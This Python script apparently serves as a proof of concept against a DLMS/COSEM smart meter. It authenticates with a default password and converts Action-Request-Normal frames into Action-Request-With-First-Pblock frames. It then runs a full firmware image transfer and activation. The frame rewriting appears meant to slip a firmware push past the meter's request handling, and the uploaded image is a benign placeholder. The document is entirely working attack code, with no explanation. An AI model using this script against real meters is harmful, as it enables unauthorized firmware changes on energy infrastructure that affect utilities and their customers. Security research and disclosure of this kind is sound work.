import socket
import struct
from gurux_dlms import GXReplyData
from gurux_dlms.enums import Authentication, InterfaceType
from gurux_dlms.objects import GXDLMSImageTransfer
from gurux_dlms.secure import GXDLMSSecureClient

client = GXDLMSSecureClient(
    useLogicalNameReferencing=True,
    clientAddress=18,
    serverAddress=1,
    forAuthentication=Authentication.HIGH,
    password=b"Gurux",
    interfaceType=InterfaceType.WRAPPER,
)

def to_action_with_first_pblock(frames, invoke_id=0xC2):
    """Convert WPDU Action-Request-Normal (c3 01) into Action-Request-With-First-Pblock (c3 04)."""
    if isinstance(frames, (bytes, bytearray)):
        frames = [frames]
    converted = []
    for frame in frames:
        wpdu_hdr = frame[:6]
        apdu = frame[8:]
        # apdu: [0]=0xc3, [1]=0x01 (normal), [2]=invoke-id, [3:12]=method-descriptor, [12]=opt-flag, [13:]=params
        if len(apdu) > 13 and apdu[0] == 0xC3 and apdu[1] == 0x01:
            method_desc = apdu[3:12]
            params = apdu[13:]
            # Action-Request-With-First-Pblock: c3 04 <invoke_id> <method_desc> <last_block=1> <block_num=1> <len> <params>
            pblock = b"\x01" + struct.pack(">I", 1) + bytes([len(params)]) + params
            new_apdu = bytes([0xC3, 0x04, invoke_id]) + method_desc + pblock
            converted.append(wpdu_hdr + struct.pack(">H", len(new_apdu)) + new_apdu)
        else:
            converted.append(frame)
    return converted

def send_frames(sock, frames):
    if isinstance(frames, (bytes, bytearray)):
        frames = [frames]
    flat = [f for item in frames for f in (item if isinstance(item, list) else [item])]
    reply = GXReplyData()
    for frame in flat:
        print(f"TX: {frame.hex(' ')}")
        sock.sendall(frame)
        try:
            data = sock.recv(4096)
            print(f"RX: {data.hex(' ')}")
            client.getData(data, reply)
        except (TimeoutError, ValueError):
            pass
    return reply

firmware_image = b"BENIGN_FW_V1.0\x00\x00" + (b"\xFF" * 496)
img = GXDLMSImageTransfer("0.0.44.0.0.255")
img.imageBlockSize = 128

with socket.create_connection(("meter", 4059), timeout=5) as s:
    # 1. Authenticate (Client 18)
    reply = send_frames(s, client.aarqRequest())
    client.parseAareResponse(reply.data)
    if client.isAuthenticationRequired:
        reply = send_frames(s, client.getApplicationAssociationRequest())
        client.parseApplicationAssociationResponse(reply.data)

    s.settimeout(0.2)

    # 2. Execute Class 18 lifecycle using Action-Request-With-First-Pblock (c3 04)
    block_count = [0]
    init_frames = to_action_with_first_pblock(
        img.imageTransferInitiate(client, "fw_v1.0", len(firmware_image)), invoke_id=0xC2
    )
    verify_frames = to_action_with_first_pblock(img.imageVerify(client), invoke_id=0xC3)
    activate_frames = to_action_with_first_pblock(img.imageActivate(client), invoke_id=0xC4)

    send_frames(s, init_frames)
    send_frames(s, img.imageBlockTransfer(client, firmware_image, block_count))
    send_frames(s, verify_frames)
    send_frames(s, activate_frames)
